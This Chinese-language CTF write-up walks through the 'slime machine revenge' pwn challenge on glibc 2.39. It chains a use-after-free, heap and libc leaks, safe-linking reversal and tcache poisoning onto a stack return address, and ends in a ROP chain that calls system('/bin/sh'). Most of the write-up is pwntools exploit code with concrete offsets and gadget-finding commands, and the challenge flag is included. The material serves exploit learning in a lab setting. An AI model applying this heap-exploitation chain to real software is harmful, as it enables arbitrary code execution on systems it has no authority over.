#Pwn

## 題目

**slime machine revenge**

Slime Slime
並附了 nc 連線和原始檔案 `dist/share/slime_machine_revenge.c`，與 [[tcache poisoning|slime machine]] 一樣，但 stack 的地址透過 `gift()` 提供
```c
void gift(){
    size_t stack_var;
    printf("gift: %p \n", (char *)&stack_var);
}
```


---
## 解題
1. 觀察題目
	1. 版本為 glibc 2.39，在取出 Tcache Chunk 時，會檢查記憶體位址是否符合 16-byte alignment
	   >[!abstract] Stack 的 16-byte alignment
	   > RSP 在特定時機必須位於 16 的倍數的記憶體位址（$\texttt{RSP}\mod 16 = 0$），由於 16 等於十六進位的 `0x10`，因此對齊的位址最後一個字元必須是 0
	   > **Stack 的對齊規則**
	   > 	- 執行 call 前，RSP % 16 = 0
	   > 	- 剛進入函式，RSP % 16 = 8
	   > call 會將 8 bytes 的 return address 推入 Stack
	   
	2. glibc 從 2.29 之後，PIE base 每個 thread 第一次呼叫 malloc 時會先配置管理用記憶體`tcache_perthread_struct` 在 heap 最前面
	   ![[tcache_pthread.png|121]]
	   ```c
		typedef struct tcache_perthread_struct {
			uint16_t counts[TCACHE_MAX_BINS]; // glibc 2.30+ 為 uint16_t；
			tcache_entry *entries[TCACHE_MAX_BINS];
		} tcache_perthread_struct;
	   ```
	   - `TCACHE_MAX_BINS`：預設為 64，代表共有 64 個不同大小的 bin
	   - `counts`：記錄每個 tcache bin 目前的 free chunk 數，預設每個 bin 最多 7 個
	   - `entries`：指向各個 bin 串列首端的指標陣列
	   
	   -> 大小：64 個 `bin` × (2 bytes `counts` + 8 bytes `entries`) = 0x280 bytes
	   -> malloc 實際配置時 + `size` 欄位 (0x8) 再 16-byte 對齊 -> <mark style="background: #FFF3A3A6;">chunk 總大小 = 0x290</mark>
	1. 題目一樣提供 stack 的地址，與 [[tcache poisoning|slime machine]] 不同的是，revenge 透過 `gift()` 提供
	   - 在 `main()` 宣告 `stack_var`：變數位於 main() 的 Stack Frame
	   - 在 `gift()` 宣告 `stack_var`：變數位於 gift() 的 Stack Frame，呼叫函式時還會額外儲存 Return Address 等資訊
1. 解題流程：
	1. 用題目提供的 stack 地址算出 `gift()`  的 return address
	2. 利用 UAF 漏洞，free 掉的 chunk 可以用 get/Set 讀寫，得到殘留在裡面的資料
	3. 洩漏 heap 位址，還原 glibc tcache 指標的「safe-linking」保護（"指標" XOR "位址>>12"），算出 heap base
	4. 利用 unsorted bin 減掉已知的 offset 洩漏 libc 位址
	5. Tcache poisoning，函式 return address 位置改成
	   ```bash
	   pop_rdi ; "/bin/sh" ; ret ; system
	   ```
2. 算出 `gift()`  的 return address：
	1. 進行 stack 16-byte alignment
	   ```python
	   r.recvuntil(b'gift: ')
		leakstack = int(r.recvline().strip()[:-1], 16) << 4
	   ```
	2. 計算 return address
	   ![[stack_function_call.png|527]]
	   `gift()` 中有宣告變數 `stack_var`、`main()` 有宣告變數 `num`
	   ```text
	   高位址
	┌────────────────────────────┐
	│   (main) Return Address    │  ← Target
	├────────────────────────────┤
	│   (main)   Saved RBP       │  8 bytes
	├────────────────────────────┤
	│   (main) variable `num`    │  8 bytes
	├────────────────────────────┤
	│   (gift) Return Address    │  8 bytes
	├────────────────────────────┤
	│   (gift)   Saved RBP       │  8 bytes
	├────────────────────────────┤
	│   (gift)  stack_var        │  8 bytes
	└────────────────────────────┘
	低位址
	   ```
	   -> 共 40 = `0x28` bytes 
	   -> 16-byte alignment -> `0x30`
	   ```python
	   retaddr = leakstack + 0x30
	   ```
3. UAF
   ```python
	create(0x60)    # idx = 0
	create(0x60)    # idx = 1
	delete(0)
	delete(1)
	get(0)          # 讀 idx = 0 殘留的資料
	r.recvuntil(b']: ')
	leakheap = u64(r.recv(5).ljust(8,b'\x00')) # 補 \0 補到 8 bytes 
   ```
4. 還原 tcache 的 safe-linking 保護
   ```python
   heapbase = leakheap << 12 
   ```
5. 計算 chunk 的位址
   ![[chunk.png|440]]
   已知 `tcache_perthread_struct` 大小為 0x290，跳過 16 = 0x10 bytes chunk header，取得 user data
   ```python
	chunk1_ptr_addr = heapbase + 0x290 + 0x10   # 跳過 0x10 bytes chunk header
	chunk2_ptr_addr = heapbase + 0x300 + 0x10
   ```
6. 改寫 `fd` (next) 指向為 return address
   ```python
	# 偽造的 fd 值，依「存放位置」重新 safe-linking 
	dec_retaddr = retaddr ^ (chunk2_ptr_addr >> 12) 
	set_info(1,p64(dec_retaddr)) # 偽造 idx = 1 的 free chunk 的 fd 指向 retaddr
   ```
7. 洩漏 libc 位址
   ```python
	create(0x60)   # idx = 2   \
	create(0x60)   # idx = 3   / 被下毒的 tcache list 
	               # 之後疊在 gift() 的 stack frame 上

	create(0x600)  # idx = 4  夠大的 chunk，free 後會進 unsorted bin
	create(0x20)   # idx = 5  墊檔，避免跟 top chunk 合併
	delete(4)
	get(4)
	r.recvuntil(b']: ')
	leaklibc = u64(r.recv(6).ljust(8,b'\x00'))
	libcbase = leaklibc - 0x204b20
   ```
   offset `0x204b20` 是透過本地連線計算出來的
   - 先進入 docker 容器 `pwn-slime-machine-revenge`內部：
     > `pwn-slime-machine-revenge` 可以在 `./dist/docker-compose.yml` 中得知
   
	   ```bash
	   sudo docker compose exec -u root pwn-slime-machine-revenge bash
	   ```
	   安裝 python3/pwntools
	   ```bash	
	   apt-get update && apt-get install -qy python3-pip
	   pip3 install pwntools --break-system-packages
	   ```
   - 創建檔案執行：(`cd home`)
	   ```python
		r = process("./chal/chal")
		...
		libc_path, libcbase = next(
			(path, base) for path, base in r.libs().items() if "libc.so.6" in path
		)
		offset = leaklibc - libcbase     
		print("offset: "+hex(offset))
	   ```
8. 用在 docker 容器內用本地連線取得其他 offsets
   ```bash
	cd /home/chal
	python3 -c "
	from pwn import *
	r = process('./chal')
	libc_path, libcbase = next((p,b) for p,b in r.libs().items() if 'libc.so.6' in p)
	libc = ELF(libc_path)
	rop = ROP(libc)
	print('system  :', hex(libc.sym['system']))
	print('pop_rdi :', hex(rop.find_gadget(['pop rdi','ret']).address))
	print('ret     :', hex(rop.find_gadget(['ret']).address))
	print('binsh   :', hex(next(libc.search(b'/bin/sh\x00'))))
	r.close()
	"
   ```
9. Tcache poisoning
   ```python
   libc_system = libcbase +  0x58750
	pop_rdi = libcbase +  0x10f84b
	ret = libcbase +  0x28a92
	binsh = libcbase +  0x1cc42f
	
	set_info(3, b'A'*0x8 + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(libc_system))
   ```

   程式執行 ret 後：
	1. 跳到 `pop rdi; ret`。
	2. 上一條 `pop rdi` 將 `bin/sh` 放進 RDI（x86-64 的第一個函式參數）。
	3. `ret` gadget 調整 Stack Alignment。
	4. 跳到 `system()`，此時 RDI 指向 /bin/sh。
   
   ```
	Payload	          大小      用途
	-----------------------------------------------------------------
	b'A'*0x8          8 bytes  Padding，saved RBP
	p64(pop_rdi)      8 bytes  將下一個值放進 RDI
	p64(binsh)        8 bytes  /bin/sh 字串的位址
	p64(ret)          8 bytes  調整 Stack Alignment
	p64(libc_system)  8 bytes  呼叫 system()
   ```
10. 結束並進入 shell
   ```python
   r.sendlineafter(b'>>> ', b'5')
	r.interactive()
   ```
11. 獲得 flag
   ![[W9-5_flag.png|536]]
12. flag = `CTF{Slimes_issss_so_cute_and_evil!!!So_crazy_you_really_love_SLIME!!!!!@~}`
   